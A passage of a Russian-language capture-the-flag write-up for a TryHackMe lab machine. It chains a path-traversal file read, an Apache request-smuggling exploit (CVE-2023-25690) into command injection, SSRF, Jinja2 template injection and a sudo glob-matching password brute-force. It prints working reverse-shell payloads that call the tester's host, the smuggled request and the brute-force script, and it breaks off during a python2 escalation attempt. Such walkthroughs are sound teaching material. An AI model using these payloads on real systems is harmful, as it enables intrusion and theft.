## ⚠️ Дисклеймер
Материалы опубликованы в образовательных целях. Все действия выполнялись в изолированной лабораторной среде.
Примечание по IP-адресам: в тексте встречаются разные адреса (10.114.182.66, 10.113.140.125, 10.112.174.54) — машина перезапускалась в ходе решения и IP менялся

<h1>
Начало 
</h1>

![img](images/37038a55_image.png)

Тачка из платформы THM. 
</p>

<h1>
Recon 
</h1>

Как обычно начинаем с перечисления открытых портов и сервисов и их версии данной тачки: 
</p>

```bash
nmap -sC -sV 10.114.182.66
Nmap scan report for 10.114.182.66
Host is up (0.081s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 41:ed:cf:46:58:c8:5d:41:04:0a:32:a0:10:4a:83:3b (RSA)
|   256 e8:f9:24:5b:e4:b0:37:4f:00:9d:5c:d3:fb:54:65:0a (ECDSA)
|_  256 57:fd:4a:1b:12:ac:7c:90:80:88:b8:5a:5b:78:30:79 (ED25519)
80/tcp open  http    Apache httpd 2.4.55 ((Unix))
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Apache/2.4.55 (Unix)
|_http-title: Site doesn't have a title (text/html).

```

Мы видим открытый порт 80 - ето  htt-server. Переходим туда и видим главную страницу со ссылкой на бета страницу. Для выявления скрытых каталогов запускаю `ffuff/feroxbuster` 
</p>

![img](images/9febd06b_0e4adee5-57b4-410b-a217-de20ca52adda.png)

```bash
 feroxbuster -u http://10.114.182.66/
```

Кликаем на ссылку и нас переносит на страницу по адресу [http://10.114.182.66/page/home.html](http://10.114.182.66/page/home.html)

![img](images/ec0f6bf6_image.png)

Но к сожалению feroxbuster ничего толкогого не вывел, поетому запускаю  ffuf со словарем 
</p>

![img](images/5c8b558a_image.png)

```bash
X$$ ➜ ffuf -u "http://10.114.182.66/FUZZ" \
  -w SecLists-master/Discovery/Web-Content/common.txt \
  -e .txt,.php,.md,.json,.js,.map,.bak,.old
  -mc 200,204,301,302,307,401,403,500 \    
  -t 25 -c 
```

Но `ffuf `тоже ничего интерсного не вывел поетому пробую прогнать директорию `/page` . Но чтобы отсортировать страницы заглушки использую ключ ` -fw 19 ` и запускаю по новой 
</p>

![img](images/d6914e16_1b36a9d8-e5e6-4b92-b302-3a5f6d360e95.png)

Но это тоже не помогло. Поэтому меняю словарь на по толще и пробую еще раз. А пока попробую ручками потыкать. При переходе на [http://10.114.182.66/page/](http://10.114.182.66/page/) можно увидеть сообщение с ошибкой:    
</p>

```php
Warning: readfile(): Filename cannot be empty in /var/www/html/index.php on line 5
```

![img](images/3ec98579_image.png)

Это указывает на то, что `index.php` на строке 5 вызывает `readfile()` с пустым аргументом. Также по выводу Wappalyzer можно понять какие технологии используются тут

**Предположу**, что ошибка возникает из-за парсера, что берет страницу и рендерит ее на `/page` Вероятно, имя `file_name/path` передаётся через параметр, который сейчас  пуст. Это может быть точкой входа для LFI/ path traversal, если параметр контролируется пользователем. 
</p>

Далее просто после `/page` подставила `index.php` и получила пустую страницe c php кодом:  
</p>

```php
<?php 
$page = $_GET['page'];
if (isset($page)) {
    readfile($page);
} else {
    header('Location: /index.php?page=home.html');
}
?>
```

![img](images/7f5a0046_image.png)

Предположение было верным. Это классическая уязвимость LFI. `readfile()` читает файл и выводит его содержимое. Параметр `page` контролируется пользователем(нами). Нет никакой фильтрации.. 
</p>

# Exploit LFI **через PATH_INFO**

Пробуем отправить такого формата запрос: 
</p>

```php

X$$ ➜ curl "http://10.113.140.125/page/index.php?page=/etc/passwd"
<?php 

$page = $_GET['page'];
if (isset($page)) {
    readfile($page);
} else {
    header('Location: /index.php?page=home.html');
}
```

Но при любом формате оно возвращает исходную страницу..хмм....кажется ето заглушка. Поетому пришлось дальше ручками тыкать в надежде получить аномальное поведение/ошибку от сервера

При вводе вот такой адреса [http://10.113.140.125/page/хуйня.html](http://10.113.140.125/page/%D1%85%D1%83%D0%B9%D0%BD%D1%8F.html) я получила ошибку. Это значит, что **`/page/@.html`** (без `?page=`) каким-то образом **передаёт ****`@.html`**** в ****`readfile()`**. То есть **имя файла берётся из PATH**, а не из query-параметра! 
</p>

```php

Warning: readfile(хуйня.html): failed to open stream: No such file or directory in /var/www/html/index.php on line 5
```

![img](images/1863e63b_image.png)

Так из етого можно сделать вывод что там скорее всего, читает **PATH_INFO** (или `REQUEST_URI`), а не `$_GET['page']`. Статическая копия `/page/index.php` с `$_GET['page']` — это **скрипт (заглушка/обманка)**.  А исполняемый `/var/www/html/index.php` делает что-то вроде: 
</p>

```php
$page = $_SERVER['PATH_INFO']; // или REQUEST_URI
readfile(urldecode($page));
```

Поетому пробую отправлять пайлоды с помощью `curl` c ключом `--path-as-is` что отключает **нормализацию пути (path normalization). **Иначе curl просто схлопывает все** ****`/../../../`**** **

При отправке запроса, получила ошибку. НО!

```bash
X$$ ➜ curl --path-as-is "http://10.113.140.125/page/etc/passwd"         

**Warning**:  readfile(etc/passwd): failed to open stream: No such file or directory in **/var/www/html/index.php** on line **5**

```

![img](images/6f280813_image.png)

ИНТЕРСНАЯ ДЕТАЛЬ:  **`readfile(etc/passwd)`** — без ведущего слэша! Apache **съел** первый `/` и в `readfile()` попало **относительное** имя `etc/passwd`. Поэтому файл не найден — скрипт ищет `etc/passwd` **относительно** **`/var/www/html/`**,  то есть  `/var/www/html/etc/passwd`, которого нет… 
</p>

A двойной слэш в `http://10.113.140.125/page//etc/passwd`  схлопывается! 
</p>

![img](images/46454278_image.png)

Поетому пробую обмануть Apache. Решение двойное кодирование (%252f):

```txt
1. Apache декодирует `%25` → `%`, но `%2f` не трогает (он уже не URL-encoded).
2. Нормализация видит `%2f` как обычные символы, а не как слэш — поэтому не съедает его.
3. Скрипт получает `%2fetc%2fpasswd` и сам декодирует `%2f` → `/` 
```

И в итоге в в `readfile()` попадает чистый абсолютный путь `/etc/passwd` . Проверяем: 
</p>

```bash
X$$ ➜ curl "http://10.113.140.125/page/%252fetc%252fpasswd"
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
```

Ураа! Мы видим вывод /etc/passwd — ето значит LFI через PATH_INFO потвержден! 
</p>

<h1>
Post-Exploit: сбор данных через LFI 
</h1>

Думаю нужно перебрать все  конфигурационные файлы и попытаться прочитать ssh-ключи. Но в ходе исследования стало ясно что нет в директории `/home`  пользователей. Но вывод команды показывает что мы в docker контейнере `http://10.113.140.125/page/%252fproc%252fself%252fmounts` . 
</p>

Информация имя хоста и IP: 
</p>

```bash
X$$ ➜ curl "http://10.113.140.125/page/%252fetc%252fhosts"
127.0.0.1       localhost
::1     localhost ip6-localhost ip6-loopback
fe00::  ip6-localnet
ff00::  ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
172.18.0.3      124a042cc76c
```

Нам нужно как-то получить шелл и попробовать реализовать **doker escape. **Мы можем читать логи/файлы.  Единстевенное что приходит на ум ето подождать вывод ffuf

После долгих переборов ffuf нашел новый файл `gen.php`

![img](images/50e87c20_image.png)

Содержимое файла `gen.php` : 
</p>

```php
<?php
function generateRandomPassword($length) {
    $password = exec("tr -dc 'a-zA-Z0-9' < /dev/urandom | head -c " . $length);
    return $password;
}
if(isset($_POST['length'])){
        $length = $_POST['length'];
        $randomPassword = generateRandomPassword($length);
        echo $randomPassword;
}else{
    echo "Please insert the length parameter in the URL";
}?>
```

![img](images/98da9d24_image.png)

В `gen.php` параметр `$length` напрямую конкатенируется в `exec()` без фильрации. Можно передать `length=1;$(...)`. Точка с запятой завершает первую команду, после чего выполняется наша вставка. Конструкция `$(...)` — это command substitution: bash сначала выполняет содержимое внутри скобок, а затем подставляет результат в командную строку.
Таким образом ввод `length=1; id;` выполнит id.  Но это сработает только при POST-запросе! МЫ не можем отправлять POST запросы..

Обнаруженная конфигурация нашей Apache 2.4.55 оказалась совместима со сценарием эксплуатации CVE-2023-25690. Ниже список CVEешек. Ищем poc и тестируем

![img](images/79083461_image.png)

Начинаю с `CVE-2023-25690` — критическая уязвимость  в Apache HTTP Server версий **2.4.0 – 2.4.55**, которая позволяет провести **HTTP Request Smuggling **(контрабанду HTTP-запросов). 
</p>

Проще говоря: злоумышленник может «подсунуть» бэкенд-серверу лишний скрытый HTTP-запрос, который тот выполнит.  Но нужно лучше  понять как оно работает на самом деле. А еще теперь понимаю почему тачка называется **Contrabando. **

## **Как работает CVE-2023-25690: разбираемся с CRLF и HTTP Request Smuggling**

> 
**CVE-2023-25690 — это «контрабанда HTTP-запросов» (HTTP Request Smuggling). Суть уязвимости в том, что Apache при проксировании не очищает управляющие символы CRLF в URL-пути, что позволяет нам «спрятать» полный POST-запрос внутри обычного GET-запроса и доставить его непосредственно на бэкенд-сервер. **

Для начала надо понять что такое **`CRLF`**** ???**

> 

 **`CRLF`**** — это последовательность из двух управляющих символов: **
</p>

- `CR` (Carriage Return) — возврат каретки, `\r`, в ASCII имеет значение `0x0D`
- `LF` (Line Feed) — перевод строки, `\n`, в ASCII имеет значение `0x0A`.

Вот как выглядит обычный запроc: 
</p>

```php
GET /index.php HTTP/1.1\r\n
Host: example.com\r\n
User-Agent: Mozilla/5.0\r\n
Connection: close\r\n
\r\n
```

Две последние последовательности `\r\n` . Где первая` \r `— завещает строку, а вторая `\n` —создаёт пустую строку, которая обозначает конец HTTP-заголовков и начало тела запроса. Из всего выше можно сделать вывод что ** CRLF не просто переносит текст на новую строку, а определяет структуру HTTP-сообщения. **

<i>**Но что происходит, когда CRLF попадает в URL??   **</i>Представим ситуацию: веб-сервер принимает URL от пользователя, а затем передаёт запрос другому серверу через reverse proxy. Как в нашем случае, мы знаем что наши запросы в Apache через внешний  proxy передаётся на внутренний  8080 порт. Вот вывод из `sites-enabled/000-default.conf` который мы прочли через LFI: 
</p>

```php
<VirtualHost *:8080>
    DocumentRoot /var/www/html
    ...
</VirtualHost>
```

При идеальном  сценарии Apache должен корректно обработать пользовательский ввод и безопасно сформировать новый HTTP-запрос для backend-сервера.  И проблема возникает когда мы будем формировать запроса без надлежащей обработки специальных символов.    ТО ест с помощтю управляющих символов `\r\n`, можем изменить структуру HTTP-сообщения.

Почему это опасно? 
</p>

> 
Потому что CRLF способен не только завершить строку, но и создать новые строки заголовков. В определённых условиях это позволяет повлиять на то, как backend-сервер интерпретирует передаваемый запрос.

Теперь можно приступить к главному блюду! 
</p>

## Exploit **CVE-2023-25690**

![img](images/76aa44ff_image.png)

Главная концепция `HTTP Request Smuggling` в том, что Apache при проксировании не очищает управляющие символы CRLF в URL-пути, что позволяет нам манипулировать структурой структуру HTTP-сообщений. 
</p>

Логичный вопрос прчем здесь **CVE-2023-25690?** Так при том что в определённых версиях Apache **2.4.0 – 2.4.55** (у нас как раз 2.4.55)  Apache **не очищает CRLF** в захваченной части URL. То есть наш пайлод попадает в уязвимый  диапазон. К сожалению пока у меня не достаточно знаний чтобы смакуя рассказывать о каких-то внутренних процессах   
</p>

После несскольких попыток перебора нужного POC нашла етот  <link-preview url="https://app.notion.com/p/445ec04b10af8088a0b4df008480a017#446ec04b10af80bd8f26da7eb4a60d94" />
Загрузила и запустила как сказано в README файле

```php
python3 smuggle_rce.py -t 10.112.174.54 -l 192.168.184.8 -p 9001
```

Не забываем предварительный запуск nc c нужным портом для обратного соединения 
</p>

```php
nc -lvnp 9001
```

Что делает скрпит? 
</p>

```php
[*] Target:           10.112.174.54:80
[*] Backend port:     8080
[*] Reverse shell to: 192.168.184.8:9001
[*] Inner body length: 122
[*] Inner body: length=1;$(echo WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE9USXVNVFk0TGpFNE5DNDRMemt3TURFZ01ENG1NUT09|base64 -d|base64 -d|bash)

---- SENDING ----
GET /page/gen.php%20HTTP/1.1%0d%0aHost:%20127.0.0.1:8080%0d%0a%0d%0aPOST%20/gen.php%20HTTP/1.1%0d%0aHost:%20127.0.0.1:8080%0d%0aContent-Type:%20application/x-www-form-urlencoded%0d%0aContent-Length:%20122%0d%0a%0d%0alength=1;$(echo%20WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE9USXVNVFk0TGpFNE5DNDRMemt3TURFZ01ENG1NUT09|base64%20-d|base64%20-d|bash) HTTP/1.1
Host: 10.112.174.54
```

Он генерирует внутренний POST-запрос к `/gen.php` с параметром `length`, в который подставляет команду. Тело запроса — `length=1;$(echo ...|base64 -d|base64 -d|bash)`  В данном случае для реверс реверс-шелла.  Затем кодирует  **команду в двойной base64.** 
Это нужно чтобы спец символы не ломали все. На бэкенде `base64 -d | base64 -d | bash` раскручивает оба слоя и выполняет исходную команду. Формирует внешний GET-запрос, в пути которого через `%0d%0a` (URL-кодированный CRLF) «спрятан» этот POST. 
</p>

И в итоге бэкенд получает два HTTP-запроса в одном соединении  **мусорный GET** и наш **полноценный POST**. Визиулизация XD
</p>

![img](images/6141b248_image.png)

И мы получаем реверс шелл! Контрабанда удалась!  
</p>

```php
connect to [192.168.184.8] from (UNKNOWN) [10.112.174.54] 48992
www-data@124a042cc76c:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![img](images/ab60ae2c_image.png)

# Network pivot

При сборе данных мы поняли что находимся в изолированной среде dokcer и классических путей Docker Escape нет, так как контейнер у нас не привилигорованный. Единственное пока на ум приходит ето 8080 порт. Мы знаем, что внешний Apache на 80 проксирует запросы на бэкенд, который слушает 8080 внутри. Так как снаружи порт  8080 **filtered** 
(`nmap -p 80,8080`),  то есть напрямую до бэкенда не достучаться.  
</p>

Но мы внутри контейнера и раз бэкенд живёт в отдельном контейнере мы можем для начала просто перебрать все живые хосты и их порты изнутри контейнера: 
</p>

```php
for i in $(seq 1 254); do (echo > /dev/tcp/172.18.0.$i/8080) 2>/dev/null && echo "172.18.0.$i:8080 open"; done
```

Скрипт вывел что открыт ` 172.18.0.3:8080 open`  а еще в ходе иследования выяснилось что на хосте открыты следующие порты` 172.18.0.1:22 open`  и  `172.18.0.1:80 open` 
</p>

Портт 80 скорее всего, **внешний Apache-прокси**, который мы видели снаружи (тот самый, что проксирует 80 → 8080 и содержит уязвимость). Порт 22 для SSH хоста.. 
Чтобы убедиться в етом вводим в контейнере и получаем подтверждение своего мысли 
</p>

```bash
curl -sI http://172.18.0.1:80/ | grep -i server 
##############################################3
Server: Apache/2.4.55 (Unix)
```

Чтобы не возиться со сбором поверхностной инфы, просто закачиваю и запускаю `linpeas.sh`

```bash
www-data@124a042cc76c:/tmp$ curl -O  "http://192.168.184.8:8000/linpeas.sh"
www-data@124a042cc76c:/tmp$ ls
www-data@124a042cc76c:/tmp$ chmod +x linpeas.sh
```

Но пока наша тулка собирает инфу попрубую поизучать что висит на 80 порту, при обращении на главную страницу с помощью culr я получила 404. Поетому попробую перебрать самые популярные страницы: 
</p>

```bash
for path in server-status server-info .htaccess .env phpinfo.php info.php test.php admin login; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://172.18.0.1:80/$path")
  echo "$path -> $code"
done
```

Но все вернуло 404, кроме .htaccess - он вернул 403 и все 
</p>

Пробую повторно просканировать сеть так как первый раз он вывел только два открытых порта на [localhost](http://localhost) и завис!

```bash
for i in $(seq 1 254); do
  for p in 22 80 443 8080 3306 6379 2375 2376 9000 5000; do
    (echo > /dev/tcp/172.18.0.$i/$p) 2>/dev/null && echo "172.18.0.$i:$p open"
  done
done
```

Вот и вывод:  
</p>

```bash
172.18.0.1:22 open
172.18.0.1:80 open
172.18.0.1:5000 open
172.18.0.2:80 open
172.18.0.3:8080 open
```

Начнем по порядку с порта на локал хосте вот что он вывел: 
</p>

```bash
curl -sI http://172.18.0.1:5000/ | grep -i server 
Server: Werkzeug/3.0.0 Python/3.8.10
```

Получается там висит как-то питон сервер Werkzeug/3.0.0 — скорее на Flack. Поетому изучем его поподробнее  
</p>

```bash
curl -s http://172.18.0.1:5000/ | head -40
#############===Вывод===###################
<!DOCTYPE html>
<html>
<head>
    <title>Website Display</title>
</head>
<body>
    <h1>Fetch Website Content</h1>
    <h2>Currently in Development</h2>
    <form method="POST">
        <label for="website_url">Enter Website URL:</label>
        <input type="text" name="website_url" id="website_url" required>
        <button type="submit">Fetch Website</button>
    </form
    <div>   
```

По выводу и строке можно понять что приложение принимает POST-параметр и делает запрос куда-то `<input type="text" name="website_url" id="website_url" required>`. 
А ето очень сильно попахивает SSRF! 
</p>

## EXPLOIT SSRF!

Чтобы убедиться в етом запускаю у себя питон сервер и попробую достучаться до него через Flack приложение. Отправляем такую команду: 
</p>

```bash
curl -s -X POST -d "website_url=http://192.168.184.8:8000" http://172.18.0.1:5000/
```

И в логах своего сервера вижу исходящий запрос. Ето подтверждает наличие SSFR 
</p>

```bash
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.112.174.54 - - [xxxxxxxx] "GET / HTTP/1.1" 200 -
```

Попробую прочитать файлы с помощью параметра `file://` 
</p>

```bash
curl -s -X POST -d "website_url=file:///etc/passwd" http://172.18.0.1:5000/
```

Вывод `/etc/passwd` хоста. Ето значит мы может собрать данные о хосте  с помощью SSRF

```bash
v>
        root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false
```

Пробуем прочитать исходники Flask-приложения, но для начала нам нужно найти их местоположение командой, которая покажет как запущено приложение
`curl -s -X POST -d "website_url=file:///proc/self/cmdline" http://172.18.0.1:5000/`                На выводе видим местоположение приложение и также пользователя `hansolo`

```py
 /usr/bin/python3/home/hansolo/app/app.py
```

Далее пробудем его прочитать: 
</p>

```bash
curl -s -X POST -d "website_url=file:///home/hansolo/app/app.py" http://172.18.0.1:5000/
```

Вывод исходного кода приложения 
</p>

```py
 <div>
        from flask import Flask, render_template, render_template_string, request
import pycurl
from io import BytesIO

app = Flask(__name__)

@app.route('/', methods=['GET', 'POST'])
def display_website():
    if request.method == 'POST':
        website_url = request.form['website_url']

        # Use pycurl to fetch the content of the website
        buffer = BytesIO()
        c = pycurl.Curl()
        c.setopt(c.URL, website_url)
        c.setopt(c.WRITEDATA, buffer)
        c.perform()
        c.close()

        # Extract the content and convert it to a string
        content = buffer.getvalue().decode('utf-8')
        buffer.close()
        website_content = '''
        <!DOCTYPE html>
<html>
<head>
    <title>Website Display</title>
</head>
<body>
    <h1>Fetch Website Content</h1>
    <h2>Currently in Development</h2>
    <form method="POST">
        <label for="website_url">Enter Website URL:</label>
        <input type="text" name="website_url" id="website_url" required>
        <button type="submit">Fetch Website</button>
    </form>
    <div>
        %s
    </div>
</body>
</html>'''%content

        return render_template_string(website_content)

    return render_template('index.html')

if __name__ == '__main__':
    app.run(host="0.0.0.0",debug=False)
```

<h2>
EXPLOIT  SSTI 
</h2>

Если внимательно изучить код приложения можно заметить что содержимое `content`  напрямую подставляется `website_content`.
А дальше  `website_content` подставляется в функцию для рендеринга `render_template_string ` Jinja2-шаблонизатора. 
</p>

```py
website_content = '''... <div> %s </div> ...''' % content
return render_template_string(website_content)
```

И если мы пропишем в content такую конструкцию `{{7*7}}`  то  `render_template_string ` выполнит его и вернет `49` . 
</p>

Чтобы реализовать ето создадим файл с нужной внутри конструкцией у себя 
</p>

```bash
echo '{{7*7}}' > /tmp/ssti.txt
```

Далее с помощью SSRF дергаем его, в етот момент запускается `app.py` и начинет рендерить 
</p>

```bash
curl -s -X POST -d "website_url=http://192.168.184.8:8000/ssti.txt" http://172.18.0.1:5000/
```

И как только придет конструкция `{{7*7}}`  попадет в `render_template_string ` то Jinja шаблонизатор выполнит его, вывод ниже: 
</p>

```bash
       .... <input type="text" name="website_url" id="website_url" required>
        <button type="submit">Fetch Website</button>
    </form>
    <div>
        49
    </div></body>....
```

SSTI - потвержден! Дальше просто из пайлод листа берем команду для получение реверс шелла и повторяем шаги что выше!  
</p>

У меня такой пайлод, сохраняем его и отправляем с помощью SSRF и ждем конект на открытом порту

```bash
ATTACKER_IP{{ cycler.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/IP_MY/4444 0>&1"').read() }}
```

Да мы получили реверс шелл в сессии юзера `hansolo`  и находимся в хосте `contrabando`

```bash
listening on [any] 4444 ...
connect to [192.168.184.8] from (UNKNOWN) [10.112.174.54] 42132
hansolo@contrabando:~$ id
id
uid=1000(hansolo) gid=1000(hansolo) groups=1000(hansolo)
hansolo@contrabando:~$ hostname
hostname
contrabando
```

<h2>
Post-Exploit: Закрепление в хостовом сервере 
</h2>

Сначала получаем user flag 
</p>

```bash
cat  hansolo_userflag.txt
THM{Th3_BeST_XXXXXXXXXXXXXX}
```

Дальше собираем информацию, попался интересный файл: 
`cat .selected_editor 
Generated by /usr/bin/select-editor
SELECTED_EDITOR="/usr/bin/vim.basic"`

Вывод sudo -l, нам говорит что hansolo  может запускать ето от` root`:
` (root) NOPASSWD: /usr/bin/bash /usr/bin/vault
 (root) /usr/bin/python* /opt/generator/app.p`

```bash
hansolo@contrabando:/$ sudo -l
Matching Defaults entries for hansolo on contrabando:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin

User hansolo may run the following commands on contrabando:
    (root) NOPASSWD: /usr/bin/bash /usr/bin/vault
    (root) /usr/bin/python* /opt/generator/app.py

```

Сначала проверяем что за файл `vault` . 
</p>

```bash
hansolo@contrabando:/$ ls -la /usr/bin/vault
-rwxr-xr-x 1 root root 601 Nov 14  2023 /usr/bin/vault
#############################################################
hansolo@contrabando:/$ cat  /usr/bin/vault
#!/bin/bash

check () {
        if [ ! -e "$file_to_check" ]; then
            /usr/bin/echo "File does not exist."
            exit 1
        fi
        compare
}

compare () {
        content=$(/usr/bin/cat "$file_to_check")

        read -s -p "Enter the required input: " user_input

        if [[ $content == $user_input ]]; then
            /usr/bin/echo ""
            /usr/bin/echo "Password matched!"
            /usr/bin/cat "$file_to_print"
        else
            /usr/bin/echo "Password does not match!"
        fi
}

file_to_check="/root/password"
file_to_print="/root/secrets"

check
```

В общем ето **shell-скрипт**, который запускается от root через `sudo`.  С помощью ИИ пришлось разобраться, ибо в bash-скриптах я не очень разбираюсь. В общем, скрипт делает следующее: Скрипт читает `/root/password` в переменную `content`, спрашивает ввод (`read -s`), сравнивает и, если совпало, выводит `/root/secrets`. Напрямую прочитать `/root/password` мы не можем  он принадлежит root

## LPE c уязвимостью: glob-инъекции

 У нас есть строка кода: 
</p>

```bash
if [[ $content == $user_input ]]; then
```

и bash внутри `[[ ]]` оператор `==` **не цитирует правую часть** — она интерпретируется как **glob-шаблон** (wildcard). То есть если ввести `*`, оно совпадёт с **любым** содержимым `/root/password` . Проверяем: 
</p>

```bash
echo "*" | sudo /usr/bin/bash /usr/bin/vault
```

Вывод указывает что Glob-инъекция подтверждена: `*` совпал с паролем, и скрипт вывел `/root/secrets` (там оказались Star Wars-факты, а не флаг) 
</p>

```bash
Password matched!
1. Lightsaber Colors: Lightsabers in Star Wars can come in various colors....
2. Darth Vader's Breathing: The iconic sound of Darth Vader's breathing..... 
```

В общем дальше мне ии помог вайбкодить скрипт для  восстановления пароля.
Раз `$user_input` — glob-шаблон, можно восстановить содержимое `/root/password` по префиксам: если ввести `prefix*`, скрипт скажет `Password matched!` только тогда, когда пароль **начинается** с `prefix`. Скрипт для перебора:

```bash
charset='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789{}_!@#$%^&*()-+='
prefix=""
while true; do
    found=0
    for ((i=0; i<${#charset}; i++)); do
        char="${charset:i:1}"
        pattern="${prefix}${char}*"
        result=$(echo "$pattern" | sudo /usr/bin/bash /usr/bin/vault 2>/dev/null)
        if echo "$result" | grep -q "Password matched!"; then
            prefix+="$char"
            echo "[+] Prefix: $prefix"
            found=1
            break
        fi
    done
    if (( !found )); then break; fi
done
echo "[+] Password: $prefix"
```

В итоге получилось восстановить пароль: ` EQu5ehwHcR`

```bash
[+] Prefix: EQu5ehwHcRfZ
[+] Prefix: EQu5ehwHcRfZ*
[+] Prefix: EQu5ehwHcRfZ**
[+] Prefix: EQu5ehwHcRfZ***
```

ЩУУУКАААА  в этот момент у меня тачка отлетела 
</p>

![img](images/9ceb6841_image.png)

Ладно начинаю цепочку заново, благо я все свои шаги записываю. 
</p>

![img](images/d5ffa8e7_image.png)

Так все продолжаем! Нужно прверить пароль 
</p>

```bash
echo "EQu5ehwHcRfZ" | sudo /usr/bin/bash /usr/bin/vault
```

Нет пароль подошел! Но я опять получила  Star Wars-факты…
</p>

Я не знаю в чем дело… А что если етот пароль не рута, а текущего пользователя hansolo ???????
Проверяем командой: 
</p>

```bash
echo "EQu5ehwHcRfZ" | sudo -S -l 
```

`sudo` принял пароль и показал список разрешённых команд. ПУПУПУП значит `EQu5ehwHcRfZ`  это пароль `hansolo` !

Вспоминаем что еще может запускать hansolo от имени root:  
`(root) /usr/bin/python* /opt/generator/app.py` 
</p>

Когда вводим команду выше то получаем список с версиями питон: 
</p>

```bash
sudo /usr/bin/python* /opt/generator/app.py
Sorry, user hansolo is not allowed to execute '/usr/bin/python2 /usr/bin/python2.7 /usr/bin/python3 /usr/bin/python3.8 /usr/bin/python3.8-config /usr/bin/python3-config /opt/generator/app.py' as root on contrabando.
```

Продуем его запустить выбирая версию 3, запрашивается пароль вводим пароль от `hansolo` :

```bash
sudo /usr/bin/python3 /opt/generator/app.py
[sudo] password for hansolo: EQu5ehwHcRfZ
```

Дальше он у нас простит вести длину пароля! я ввела 12
Затем запрашивает о возможных словах для пароля.. Тоже ввожу 
</p>

```bash
sudo /usr/bin/python3 /opt/generator/app.py
Enter the desired length of the password: 12
12
Any words you want to add to the password? worl
worl
Generated Password: >GF%k0NmJ*;L
```

Мне просто создали пароль 
</p>

Иду чекать сам файл ! `/opt/generator/app.py` который принадлежит root. 
Вот и тело генератора

```bash
hansolo@contrabando:~$ ls -la /opt/generator/app.py
-rw-r--r-- 1 root root 721 Nov 14  2023 /opt/generator/app.py
##############################################################
hansolo@contrabando:~$ cat /opt/generator/app.py
import random
import string

def generate_password(length):
    characters = string.ascii_letters + string.digits + string.punctuation
    random.seed()
    secret = input("Any words you want to add to the password? ")
    password_characters = list(characters + secret)
    random.shuffle(password_characters)
    password = ''.join(password_characters[:length])

    return password

try:
    length = int(raw_input("Enter the desired length of the password: "))
except NameError:
    length = int(input("Enter the desired length of the password: "))
except ValueError:
    print("Invalid input. Using default length of 12.")
    length = 12

password = generate_password(length)
print("Generated Password:", password)
```

Пробую запустить тоже самое с python2 
</p>

```bash
sudo /usr/bin/python2 /opt/generator/app.py
Enter the desired length of the password: 12
Any words you want to add to the password? хуйня
```

Но моя кириллица поломала все. Пробую по новой только латиницей.. 
НО оно опять падает той же ошибкой… 
</p>

```bash
sudo /usr/bin/python2 /opt/generator/app.py
Enter the desired length of the password: 12
12
Any words you want to add to the password? milk
milk
Traceback (most recent call last):
  File "/opt/generator/app.py", line 22, in <module>
    password = generate_password(length)
  File "/opt/generator/app.py", line 7, in generate_password
    secret = input("Any words you want to add to the password? ")
  File "<string>", line 1, in <module>
NameError: name 'milk' is not defined
```

